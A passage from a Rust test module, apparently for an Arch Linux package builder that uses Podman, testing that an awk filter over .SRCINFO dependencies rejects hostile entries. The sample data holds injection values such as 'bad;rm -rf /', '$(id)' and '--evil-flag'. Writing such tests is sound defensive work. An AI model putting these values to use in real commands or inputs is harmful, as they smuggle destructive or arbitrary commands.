        assert!(sh_check.success(), "Containerfile RUN body MUST be valid POSIX /bin/sh: {run_body}");
        assert_eq!(
            arch_oci_build_extra_args(PodmanStorageBackend::LiveIsoVfs),
            &["--layers=false", "--security-opt", "label=disable"]
        );
        assert!(arch_oci_build_extra_args(PodmanStorageBackend::NativeOverlay).is_empty());
        assert!(arch_oci_build_extra_args(PodmanStorageBackend::FuseOverlayFs).is_empty());

        // Exercise the exact `.SRCINFO` awk dep filter against versioned specs, `_x86_64`, `checkdepends`, and injections!
        let sample_si = "\
pkgbase = demo
\tdepends = foo >= 1.0
\tdepends_x86_64 = glibc=2.40
\tmakedepends = cmake: build tool
\tcheckdepends_x86_64 = python-pytest
\tdepends = --evil-flag
\tdepends = bad;rm -rf /
\tdepends = $(id)
\tdepends = .hidden-dot
\tdepends = ..traversal
";
        let mut child = Command::new("awk")
            .env("LC_ALL", "C")
            .args(["-F=", ARCH_OCI_SRCINFO_AWK_PROGRAM])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("spawn awk");
        {
            use std::io::Write;
            child.stdin.take().unwrap().write_all(sample_si.as_bytes()).unwrap();
        }
        let out = child.wait_with_output().unwrap();
        assert!(out.status.success());
        let mut deps: Vec<String> = String::from_utf8_lossy(&out.stdout)
            .lines()
            .map(str::to_string)
            .collect();
        deps.sort();
        assert_eq!(deps, vec!["cmake", "foo", "glibc", "python-pytest"]);
    }
}
